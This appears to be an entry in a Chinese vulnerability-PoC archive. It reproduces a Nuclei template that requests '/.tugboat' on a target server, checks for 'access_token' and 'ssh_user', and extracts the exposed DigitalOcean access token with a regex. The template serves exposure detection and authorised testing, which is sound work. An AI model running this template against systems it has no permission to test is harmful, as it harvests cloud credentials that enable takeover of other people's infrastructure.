---
title: 'tugboat-config-exposure: Tugboat Configuration File Exposure'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Tugboat
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/tokens/digitalocean/tugboat-config-exposure.yaml
biupoc_url: https://poc.biu.life/ti/tp7vFaJqKY6CBV0ct2Tcxvd7Z9klTD_2XCo1LZ2BjdimO1Q1N9D0KloRxE0LZNK8sYpowYdnIFS5GBMpSl3tdxYQk44ZFqY
references:
- https://s4e.io/tools/tugboat-configuration-file-exposure-detection-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/tokens/digitalocean/tugboat-config-exposure.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.5.7
- https://docs.tugboatqa.com/reference/tugboat-configuration/
- https://docs.tugboatqa.com/setting-up-tugboat/create-a-tugboat-config-file/index.html
---

# tugboat-config-exposure: Tugboat Configuration File Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tp7vFaJqKY6CBV0ct2Tcxvd7Z9klTD_2XCo1LZ2BjdimO1Q1N9D0KloRxE0LZNK8sYpowYdnIFS5GBMpSl3tdxYQk44ZFqY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Tugboat
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A Tugboat configuration file was discovered. Tugboat is a command line tool for interacting with DigitalOcean droplets.

## PoC

```yaml
id: tugboat-config-exposure

info:
  name: Tugboat Configuration File Exposure
  author: geeknik
  severity: critical
  description: A Tugboat configuration file was discovered. Tugboat is a command line tool for interacting with DigitalOcean droplets.
  reference:
    - https://github.com/petems/tugboat
    - https://www.digitalocean.com/community/tools/tugboat
  metadata:
    max-request: 1
  tags: tugboat,config,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/.tugboat"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - "authentication"
          - "access_token"
          - "ssh_user"
        condition: and

    extractors:
      - type: regex
        part: body
        regex:
          - 'access_token: .*'
# digest: 490a004630440220650e165c38f0c84b126f786c6d83a1654e3bdbeb1047b53b92fbd8002861a59902201207b06d0b987759234148bcf2240497bc2872f1fcd550d0cc32fd0b970513fd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tugboat-config-exposure-tugboat-configuration-file-exposure.yaml`](../../pocs/2025/2025_tugboat-config-exposure-tugboat-configuration-file-exposure.yaml)


## 参考链接

- https://s4e.io/tools/tugboat-configuration-file-exposure-detection-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/tokens/digitalocean/tugboat-config-exposure.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.5.7
- https://docs.tugboatqa.com/reference/tugboat-configuration/
- https://docs.tugboatqa.com/setting-up-tugboat/create-a-tugboat-config-file/index.html
